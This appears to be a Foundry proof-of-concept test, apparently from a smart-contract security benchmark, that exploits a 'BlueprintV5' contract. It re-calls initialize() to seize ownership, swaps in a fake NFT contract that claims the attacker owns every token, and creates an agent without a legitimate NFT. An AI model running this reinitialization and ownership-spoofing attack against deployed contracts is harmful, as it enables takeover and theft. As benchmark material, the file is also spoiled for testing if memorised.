// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FakeNFT_594_L10_r1 {
    address public owner;
    constructor(address _owner) { owner = _owner; }
    function ownerOf(uint256) external view returns (address) { return owner; }
}

contract Exploit_594_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);

        bool vuln = false;

        // Attempt to reinitialize the already-initialized BlueprintV5
        vm.prank(attacker);
        try blueprint.initialize() {
            vuln = true;
            // Attacker is now owner; deploy fake NFT and set it
            FakeNFT_594_L10_r1 fake = new FakeNFT_594_L10_r1(attacker);
            vm.prank(attacker);
            blueprint.setNFTContractAddress(address(fake));

            // Create agent with NFT using fake contract
            bytes32 pid = keccak256("test-project");
            vm.prank(attacker);
            blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", 1);

            // Harmful outcome: agent created without legitimate NFT
            assertEq(uint(blueprint.nftTokenIdMap(1)), 2, "agent should be created");
        } catch {
            // Fallback: try createAgentWithNFT with unset (zero) NFT contract address
            bytes32 pid = keccak256("test-project-fallback");
            vm.prank(attacker);
            try blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", 1) {
                vuln = true;
            } catch {}
        }

        assertTrue(vuln, "no vulnerability demonstrated");
    }
}
